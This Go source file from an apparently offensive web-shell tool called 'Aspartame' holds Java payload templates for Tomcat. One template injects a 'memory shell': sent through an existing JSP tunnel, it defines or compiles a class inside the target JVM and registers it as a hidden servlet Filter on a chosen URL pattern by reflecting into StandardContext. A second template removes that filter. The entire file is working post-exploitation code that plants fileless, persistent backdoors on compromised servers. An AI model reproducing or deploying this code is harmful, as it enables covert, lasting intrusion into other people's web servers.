package memshell

import "strings"

// injectorSource 生成注册内存马的 payload 源码：由现有 JSP 隧道（ECDH/MAGIC）
// 编译执行，在目标 JVM 里 defineClass/编译宿主类并以 Filter 形式注册。
// hostClassB64 非空时直接用预编译字节码；否则把宿主源码带给目标端 ToolProvider 编译。
const injectorTemplate = `
        // ===== Aspartame memory shell injector =====
        try {
            class LDX extends ClassLoader {
                LDX(ClassLoader p) { super(p); }
                Class<?> d(byte[] b) { return defineClass(null, b, 0, b.length); }
            }
            class Mem {
                Class<?> define(byte[] b) {
                    ClassLoader p = Thread.currentThread().getContextClassLoader();
                    if (p == null) p = Mem.class.getClassLoader();
                    return new LDX(p).d(b);
                }
                Class<?> compileOnTarget(String name, String src) throws Exception {
                    javax.tools.JavaCompiler jc = javax.tools.ToolProvider.getSystemJavaCompiler();
                    if (jc == null) throw new Exception("目标 JRE 不包含编译器：请在使用 Aspartame 的本机安装 JDK，或让目标 Tomcat 运行在 JDK 上");
                    final String code = src;
                    javax.tools.JavaFileObject srcObj = new javax.tools.SimpleJavaFileObject(java.net.URI.create("string:///" + name + ".java"), javax.tools.JavaFileObject.Kind.SOURCE) {
                        public CharSequence getCharContent(boolean ignoreEncodingErrors) { return code; }
                    };
                    final java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
                    javax.tools.JavaFileObject outObj = new javax.tools.SimpleJavaFileObject(java.net.URI.create("mem:///" + name), javax.tools.JavaFileObject.Kind.CLASS) {
                        public java.io.OutputStream openOutputStream() { return bos; }
                    };
                    javax.tools.StandardJavaFileManager sfm = jc.getStandardFileManager(null, null, null);
                    javax.tools.JavaFileManager fm = new javax.tools.ForwardingJavaFileManager<javax.tools.StandardJavaFileManager>(sfm) {
                        public javax.tools.JavaFileObject getJavaFileForOutput(javax.tools.JavaFileManager.Location location, String className, javax.tools.JavaFileObject.Kind kind, javax.tools.FileObject sibling) {
                            return outObj;
                        }
                    };
                    boolean okc = jc.getTask(null, fm, null, null, null, java.util.Arrays.asList(srcObj)).call();
                    fm.close();
                    if (!okc) throw new Exception("目标端 javac 编译失败");
                    return define(bos.toByteArray());
                }
                java.lang.reflect.Field field(Class<?> c, String n) {
                    while (c != null) {
                        try { java.lang.reflect.Field f = c.getDeclaredField(n); f.setAccessible(true); return f; } catch (Throwable t) { c = c.getSuperclass(); }
                    }
                    return null;
                }
                Object findStd(Object o) throws Exception {
                    for (int i = 0; i < 4 && o != null; i++) {
                        if (o.getClass().getName().endsWith("StandardContext")) return o;
                        Object next = null;
                        Class<?> c = o.getClass();
                        while (c != null && next == null) {
                            java.lang.reflect.Field[] fs = c.getDeclaredFields();
                            for (int j = 0; j < fs.length && next == null; j++) {
                                java.lang.reflect.Field f = fs[j];
                                if (f.getName().equals("context") || f.getType().getName().endsWith("StandardContext")) {
                                    try { f.setAccessible(true); Object v = f.get(o); if (v != null) next = v; } catch (Throwable ig) {}
                                }
                            }
                            c = c.getSuperclass();
                        }
                        o = next;
                    }
                    throw new Exception("未找到 Tomcat StandardContext（只支持 Tomcat / Spring Boot 内嵌 Tomcat）");
                }
                Class<?> tdClass(String a, String b) throws Exception {
                    try { return Class.forName(a); } catch (Throwable t) { return Class.forName(b); }
                }
                java.lang.reflect.Method m1(Class<?> c, String n, int pc) {
                    while (c != null) {
                        java.lang.reflect.Method[] ms = c.getDeclaredMethods();
                        for (int i = 0; i < ms.length; i++) {
                            if (ms[i].getName().equals(n) && ms[i].getParameterTypes().length == pc) { ms[i].setAccessible(true); return ms[i]; }
                        }
                        c = c.getSuperclass();
                    }
                    return null;
                }
                void reg(Object std, Object filter, String name, String cls, String pattern) throws Exception {
                    Class<?> fd = tdClass("org.apache.tomcat.util.descriptor.web.FilterDef", "org.apache.catalina.deploy.FilterDef");
                    Object def = fd.newInstance();
                    fd.getMethod("setFilterName", String.class).invoke(def, name);
                    try { fd.getMethod("setFilterClass", String.class).invoke(def, cls); } catch (Throwable ig) {}
                    try { fd.getMethod("setFilter", Class.forName("javax.servlet.Filter")).invoke(def, filter); } catch (Throwable ig) {}
                    java.lang.reflect.Method mAdd = m1(std.getClass(), "addFilterDef", 1);
                    if (mAdd == null) throw new Exception("当前 Tomcat 不支持 addFilterDef");
                    mAdd.invoke(std, def);
                    Class<?> fmc = tdClass("org.apache.tomcat.util.descriptor.web.FilterMap", "org.apache.catalina.deploy.FilterMap");
                    Object fm = fmc.newInstance();
                    fmc.getMethod("setFilterName", String.class).invoke(fm, name);
                    fmc.getMethod("addURLPattern", String.class).invoke(fm, pattern);
                    java.lang.reflect.Method mMap = m1(std.getClass(), "addFilterMap", 1);
                    if (mMap == null) mMap = m1(std.getClass(), "addFilterMapBefore", 1);
                    if (mMap == null) throw new Exception("当前 Tomcat 不支持 addFilterMap");
                    mMap.invoke(std, fm);
                    java.lang.reflect.Method mStart = m1(std.getClass(), "filterStart", 0);
                    if (mStart != null) try { mStart.invoke(std); } catch (Throwable ig) {}
                }
            }
            String hostClassB64 = "{{CLASS_B64}}";
            String hostSourceB64 = "{{SOURCE_B64}}";
            String hostName = "{{CLASS}}";
            String filterName = "{{FILTER_NAME}}";
            String urlPattern = "{{URL_PATTERN}}";
            Mem mem = new Mem();
            Class<?> host;
            String how;
            if (hostClassB64.length() > 0) {
                host = mem.define(java.util.Base64.getDecoder().decode(hostClassB64));
                how = "precompiled";
            } else {
                host = mem.compileOnTarget(hostName, new String(java.util.Base64.getDecoder().decode(hostSourceB64), "UTF-8"));
                how = "target-compiled";
            }
            Object filter = host.newInstance();
            Object std = mem.findStd(application);
            mem.reg(std, filter, filterName, hostName, urlPattern);
            out.print("OK memshell filter=" + filterName + " url=" + urlPattern + " class=" + hostName + " mode=" + how + " context=" + std.getClass().getName());
        } catch (Throwable t) {
            out.print("ERROR:" + t);
        }
`

// uninstallSource 生成卸载内存马的 payload 源码：按 filterName 从 StandardContext
// 移除 FilterDef/FilterMap/FilterConfig，无需重启容器。
const uninstallTemplate = `
        // ===== Aspartame memory shell uninstall =====
        try {
            class UMem {
                Object findStd(Object o) throws Exception {
                    for (int i = 0; i < 4 && o != null; i++) {
                        if (o.getClass().getName().endsWith("StandardContext")) return o;
                        Object next = null;
                        Class<?> c = o.getClass();
                        while (c != null && next == null) {
                            java.lang.reflect.Field[] fs = c.getDeclaredFields();
                            for (int j = 0; j < fs.length && next == null; j++) {
                                java.lang.reflect.Field f = fs[j];
                                if (f.getName().equals("context") || f.getType().getName().endsWith("StandardContext")) {
                                    try { f.setAccessible(true); Object v = f.get(o); if (v != null) next = v; } catch (Throwable ig) {}
                                }
                            }
                            c = c.getSuperclass();
                        }
                        o = next;
                    }
                    throw new Exception("未找到 Tomcat StandardContext");
                }
                java.lang.reflect.Method m1(Class<?> c, String n, int pc) {
                    while (c != null) {
                        java.lang.reflect.Method[] ms = c.getDeclaredMethods();
                        for (int i = 0; i < ms.length; i++) {
                            if (ms[i].getName().equals(n) && ms[i].getParameterTypes().length == pc) { ms[i].setAccessible(true); return ms[i]; }
                        }
                        c = c.getSuperclass();
                    }
                    return null;
                }
                boolean unreg(Object std, String name) throws Exception {
                    boolean any = false;
                    try {
                        java.lang.reflect.Method mFind = m1(std.getClass(), "findFilterDef", 1);
                        java.lang.reflect.Method mDel = m1(std.getClass(), "removeFilterDef", 1);
                        if (mFind != null && mDel != null) {
                            Object def = mFind.invoke(std, name);
                            if (def != null) { mDel.invoke(std, def); any = true; }
                        }
                    } catch (Throwable ig) {}
                    try {
                        java.lang.reflect.Method mFindMaps = m1(std.getClass(), "findFilterMaps", 0);
                        java.lang.reflect.Method mDelMap = m1(std.getClass(), "removeFilterMap", 1);
                        if (mFindMaps != null && mDelMap != null) {
                            Object maps = mFindMaps.invoke(std);
                            if (maps instanceof Object[]) {
                                Object[] arr = (Object[]) maps;
                                for (int i = 0; i < arr.length; i++) {
                                    try {
                                        String n = (String) arr[i].getClass().getMethod("getFilterName").invoke(arr[i]);
                                        if (name.equals(n)) { mDelMap.invoke(std, arr[i]); any = true; }
                                    } catch (Throwable ig) {}
                                }
                            }
                        }
                    } catch (Throwable ig) {}
                    try {
                        Class<?> c = std.getClass();
                        while (c != null) {
                            try {
                                java.lang.reflect.Field f = c.getDeclaredField("filterConfigs");
                                f.setAccessible(true);
                                Object v = f.get(std);
                                if (v instanceof java.util.Map) ((java.util.Map) v).remove(name);
                                break;
                            } catch (Throwable ig) { c = c.getSuperclass(); }
                        }
                    } catch (Throwable ig) {}
                    return any;
                }
            }
            String filterName = "{{FILTER_NAME}}";
            UMem um = new UMem();
            Object std = um.findStd(application);
            boolean removed = um.unreg(std, filterName);
            out.print(removed ? ("OK memshell removed: " + filterName) : ("ERROR: 未找到内存马过滤器: " + filterName));
        } catch (Throwable t) {
            out.print("ERROR:" + t);
        }
`

func injectorSource(className, filterName, urlPattern, classB64, sourceB64 string) string {
	s := injectorTemplate
	s = strings.ReplaceAll(s, "{{CLASS_B64}}", classB64)
	s = strings.ReplaceAll(s, "{{SOURCE_B64}}", sourceB64)
	s = strings.ReplaceAll(s, "{{CLASS}}", className)
	s = strings.ReplaceAll(s, "{{FILTER_NAME}}", filterName)
	return strings.ReplaceAll(s, "{{URL_PATTERN}}", urlPattern)
}

func uninstallSource(filterName string) string {
	return strings.ReplaceAll(uninstallTemplate, "{{FILTER_NAME}}", filterName)
}
